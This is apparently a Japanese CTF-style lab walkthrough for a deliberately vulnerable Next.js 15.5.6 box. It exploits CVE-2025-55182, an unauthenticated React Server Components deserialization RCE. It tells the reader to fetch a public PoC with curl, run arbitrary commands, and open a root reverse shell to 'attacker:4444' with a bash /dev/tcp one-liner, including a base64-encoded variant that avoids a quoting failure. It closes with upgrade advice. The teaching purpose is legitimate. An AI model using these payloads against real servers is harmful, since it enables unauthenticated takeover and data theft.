# 03. box3 — React2Shell (CVE-2025-55182)

未認証の **React Server Components デシリアライズ RCE**。細工した Server Action リクエストで
Node を直接乗っ取り、root シェルまで取る。

- 対象: `box3-react2shell.local:3000`（自作 Next.js 15.5.6 / App Router）
- PoC: 攻撃箱には**最初は入っていない**。下記 0) で GitHub から自分で取得する（出典: surajhacx/react2shellpoc）
- ⚠️ ラボ内の box3 のみを対象にすること。

## 前提
```bash
make up                 # box3 を含む全箱を起動（初回は next build で時間がかかる）
# ブラウザ確認（任意）: http://localhost:3000 に「それっぽいログイン画面」が出る
make attack             # 攻撃箱に入る（kali@attacker）
```

## 0) PoC を入手する（最初は攻撃箱に入っていない）
この箱の PoC は**あえて同梱していない**。box1 の辞書・box2 の JNDI kit と同じく、
**公開 PoC を自分で GitHub から取ってくる**体験をしてもらうため。

- 出典: https://github.com/surajhacx/react2shellpoc の `exploit.py`

攻撃箱の中で、どちらかの方法で `~/exploits/react2shell/exploit.py` を作る：
```bash
# 方法A: 中身を読んでコピペで作る
#   ブラウザで raw を開き全選択コピー → 下を実行 → 貼り付け → 最後に Ctrl-D
#   raw: https://raw.githubusercontent.com/surajhacx/react2shellpoc/main/exploit.py
cat > ~/exploits/react2shell/exploit.py

# 方法B: curl で一発取得（貼り付けミスが無いのでこちらが確実）
curl -fsSL -o ~/exploits/react2shell/exploit.py \
  https://raw.githubusercontent.com/surajhacx/react2shellpoc/main/exploit.py
```
> 上流に LICENSE は無い。授業内で出典を明示したうえで利用する。

## 1) RCE 確認（id）
```bash
python3 ~/exploits/react2shell/exploit.py \
  -t http://box3-react2shell.local:3000 -c id
```
成功すると `[+] EXPLOITATION SUCCESSFUL` とともに `uid=0(root) gid=0(root) ...` が出る。
コマンド結果はレスポンスヘッダ `x-action-redirect` の `/login?a=<出力>` に埋め込まれて返る。

> なぜ通る？ 脆弱性は **このアプリのコードではなく Next.js 15.5.6 内蔵の
> react-server-dom-webpack のデシリアライザ**にある。`Next-Action` 付き POST のボディ
> （React Flight 形式）復元時に `__proto__` / `constructor` を辿られて `Function` 実行に至る。

## 2) 任意コマンド
```bash
python3 ~/exploits/react2shell/exploit.py \
  -t http://box3-react2shell.local:3000 -c "cat /etc/passwd"
python3 ~/exploits/react2shell/exploit.py \
  -t http://box3-react2shell.local:3000 -c "ls -la /app"
```

## 3) リバースシェル（root 取得）
box3 は Node を root で実行しているため、取れるシェルも root。
まず **素直に書いて失敗する**ところを体験し、理由を理解してから base64 で回避する。

### 3-1) まず素直なワンライナーを投げてみる（＝失敗する）
```bash
# ペイン1: リスナ（戻り先 = 攻撃箱 attacker:4444）。先に起動しておく
nc -lvnp 4444

# ペイン2: よくあるリバースシェルをそのまま投げる
python3 ~/exploits/react2shell/exploit.py -t http://box3-react2shell.local:3000 \
  -c 'bash -c "bash -i >& /dev/tcp/attacker/4444 0>&1"'
```
→ **`HTTP 500 Internal Server Error`（EXPLOITATION FAILED）** になり、シェルは返らない。

**なぜ失敗する？** この PoC は実行コマンドを **JSON 文字列の中**に埋め込むが、PoC 側のサニタイズは
`'`（シングルクォート）と `\` しかエスケープしない。コマンド中の **`"`（ダブルクォート）が
JSON 文字列を途中で閉じてしまい**、サーバ側の JSON パースが壊れて 500 になる。
`id` が通ったのは特殊文字を含まなかったから＝脆弱性ではなく**入力エンコーディングの問題**。

### 3-2) base64 でエンコードして回避する（＝成功する）
コマンドを base64 で固めれば `"`/`'`/`\` を一切含まず JSON を壊さない。
デコードして **bash にパイプ**する（`/dev/tcp` は bash 専用機能。この箱は最小構成で `nc` 等は無い）。
下の b64 は `bash -i >& /dev/tcp/attacker/4444 0>&1`：
```bash
python3 ~/exploits/react2shell/exploit.py -t http://box3-react2shell.local:3000 \
  -c 'echo YmFzaCAtaSA+JiAvZGV2L3RjcC9hdHRhY2tlci80NDQ0IDA+JjE=|base64 -d|bash'
```
> シェルが張られている間 `execSync` が返らないため、**PoC 側は15秒で `CONNECTION TIMEOUT` と出て「失敗」表示**になる。
> これは想定どおり。ペイン1 の `nc` に接続が返っていれば成功で、`id` で root を確認できる。
> 任意の b64 は `printf '%s' '<rev-shell>' | base64 -w0` で作れる。

## 4) フラグ回収 → 侵入完了
ペイン1 の `nc` に返った **root シェル**で、box1/box2 と同じ“お作法”のフラグを読む。
```bash
id                     # → uid=0(root) を再確認
cat /root/root.txt     # → フラグ（CTF 定番。固定ハッシュ）
```
→ **フラグゲットで侵入完了。**

## つまずきポイント
- **`-t` を付け忘れると既定の `http://hacx.me` を叩く**。必ずラボ内 box3 を `http://` 付きで指定する。
- スキーム無指定（`-t box3-react2shell.local:3000`）だと `https://` になり繋がらない。`http://` を明記。
- `[X] EXPLOITATION FAILED` の場合:
  - box3 が起動しているか（`make ps`、ブラウザで `http://localhost:3000`）。
  - 攻撃箱から名前解決できるか（`getent hosts box3-react2shell.local` / `curl -s http://box3-react2shell.local:3000 -o /dev/null -w '%{http_code}\n'`）。
  - `next build` 完了後に起動しているか（初回は時間がかかる。`make logs` で確認）。

## 学びのまとめ
- 自分のアプリコードが健全でも、**脆弱バージョンのフレームワークを使っているだけで未認証 RCE** になり得る。
- 対策は単純で確実: **依存を修正版へ上げる**（`react-server-dom-webpack` 19.0.1 / 19.1.2 / 19.2.1 以上、
  対応する Next.js へ更新）。この箱は教材のため**あえて `next@15.5.6` を厳密固定**している。
